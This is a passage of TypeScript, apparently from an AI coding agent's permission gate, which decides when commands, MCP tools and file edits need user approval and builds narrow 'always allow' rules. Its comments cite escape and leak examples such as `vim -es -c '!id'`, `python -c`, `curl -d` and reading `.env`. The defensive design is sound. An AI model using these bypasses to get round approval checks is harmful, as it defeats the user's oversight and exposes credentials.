        if (mode !== 'yolo' && this.opts.readOnlyCommands && typeof input.command === 'string' && !prefilter({ tool: input.tool, input, args: { command: input.command }, reason: `command in ${mode} mode` }, this.opts.workspace) && readOnlyCommand(input.command, input.cwd ?? this.opts.workspace, this.opts.workspace)) return { decision: 'allow', reason: 'read-only command inside the workspace (auto-approve: read-only commands)' };
        return { decision: mode === 'yolo' ? 'allow' : 'ask', reason: `command in ${mode} mode${mode === 'yolo' && confined ? `; its write targets are only known when it runs (${confined})` : ''}` };
      case 'mcp':
        if (input.trusted) return { decision: 'allow', reason: 'trusted MCP server' };
        if (mode === 'auto') return { decision: 'ask', reason: `${AUTO_MODE_REASON} MCP tool` };
        return { decision: mode === 'yolo' ? 'allow' : 'ask', reason: `MCP tool in ${mode} mode` };
    }
  }

  /**
   * A narrow "always allow" rule to offer for this call. Never a blanket rule for interpreters, compound commands,
   * secret files, agent-control files or MCP tools (whose arguments no rule can see).
   *  - an interpreter or script runner gets the exact command, except `python -m <test/lint module>` (`bash(python -m
   *    pytest*)`), which can only run that module; never `bash(python*)`, which would allow `python -c <anything>`;
   *  - a program followed by a flag (`git -c …`, `find . -exec …`, `curl -d …`) gets the exact command, not `git*`;
   *  - `npm run <script>` keeps the script name in the rule.
   * T136 round 2: a wrapper (`timeout 5 …`, `env …`), a program whose arguments can run code or send data (find, sed,
   * awk, ssh, curl, tar, docker …, round 3: editors and pagers such as vim, emacs, nano, less, ed, and any program named
   * by a path such as `./run.sh`), an install (`npm install`, `pip install -r …`) and a runner with anything but a
   * test/lint tool (`uv run python …`) get the exact command; `uv run pytest` gets `bash(uv run pytest*)`.
   * T137 round 2: never a rule that could not lift the ask it is offered for (the credential floor, `cat .env`; a
   * self-modification edit such as Makefile needs a rule naming the file).
   */
  static suggestRule(input: CheckInput, workspace?: string): string | undefined {
    if (input.command !== undefined) {
      const cmd = input.command.trim();
      if (UNSAFE_FOR_RULES.test(cmd) || splitCommandSegments(cmd).length > 1) return undefined;
      const t = tokens(cmd);
      if (!t.length) return undefined;
      const prog = path.basename(t[0]!);
      const exact = `${input.tool}(${cmd})`;
      const first = (cmd.match(/^\S+/)?.[0] ?? '').replace(/^["']|["']$/g, '');
      // a leading assignment or wrapper (stripped by tokens()): only the line as written
      if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(first) || RULE_WRAPPERS.test(path.basename(first))) return exact;
      if (INTERPRETERS.test(prog)) return t[1] === '-m' && t[2] && SAFE_PY_MODULES.test(t[2]) && /^python\d*(\.\d+)?$/.test(prog) ? `${input.tool}(${t[0]} -m ${t[2]}*)` : exact;
      // round 3: editors and pagers run commands from their flags (`vim -es -c '!id'`, `less` with `!`), and a program
      // named by a path (`./run.sh`) is the project's own code: neither gets a prefix rule
      if (EXACT_ONLY_PROGRAMS.test(prog) || RULE_WRAPPERS.test(prog) || t[0]!.includes('/')) return exact;
      // T340 round 3: a runner's command-running subcommand (`direnv exec`, `pixi run`, `nix develop`) other than the test
      // tool runners below gets the exact command
      if (WRAPPERS[prog]?.sub?.includes(t[1] ?? '') && RUNNERS[prog] !== t[1]) return exact;
      if (RUNNERS[prog] && t[1] === RUNNERS[prog]) return t[2] && SAFE_RUN_PROGRAMS.test(path.basename(t[2])) && !t[2].includes('/') ? `${input.tool}(${t.slice(0, 3).join(' ')}*)` : exact;
      // `npm install`, `pip install -r r.txt`, `uv pip install`, `python -m pip install` (the latter is caught above)
      if (prog !== 'git' && t.slice(1, 3).some((w) => INSTALL_SUBCOMMANDS.test(w))) return exact;
      if (prog === 'git' && !(t[1] && GIT_PREFIX_SUBCOMMANDS.test(t[1]))) return exact;
      let n = t[1] && !t[1].startsWith('-') ? 2 : 1;
      if (/^(?:npm|pnpm|yarn|bun)$/.test(prog) && t[1] === 'run' && t[2] && !t[2].startsWith('-')) n = 3;
      if (n === 1 && isBroadProgram(prog)) return exact;
      const rule = `${input.tool}(${t.slice(0, n).join(' ')}*)`;
      // T137: a broad rule would not lift the credential floor for this very command (`cat .env`); the exact one does
      if (workspace && credentialExfilHit(cmd, workspace, input.tool)) return exact;
      return rule;
    }
    if (input.domain) return `${input.tool}(domain:${input.domain})`;
    if (input.paths?.length && workspace) {
      const rels = input.paths.map((p) => path.relative(workspace, p.path).split(path.sep).join('/'));
      if (input.kind === 'read') return rels.length === 1 ? `${input.tool}(${rels[0]})` : undefined;
      if (rels.some((r) => AGENT_CONTROL(r) || r.startsWith('..'))) return rels.length === 1 ? `${input.tool}(${rels[0]})` : undefined;
      // T137: a file that changes the agent or runs code later (Makefile, package.json …) asks unless a rule names it
      if (input.paths.some((p) => selfModificationPath(p.path, workspace))) return rels.length === 1 ? `${input.tool}(${rels[0]})` : undefined;
      const dir = path.posix.dirname(rels[0]);
      return `${input.tool}(${dir === '.' ? '*' : `${dir}/**`})`;
    }
    // an MCP tool's arguments are invisible to rules: a bare tool name would allow every later argument (T307).
    // Trust the whole server (`trusted` in its config) if that is what you mean.
    if (input.kind === 'network') return input.tool;
    return undefined;
  }
}
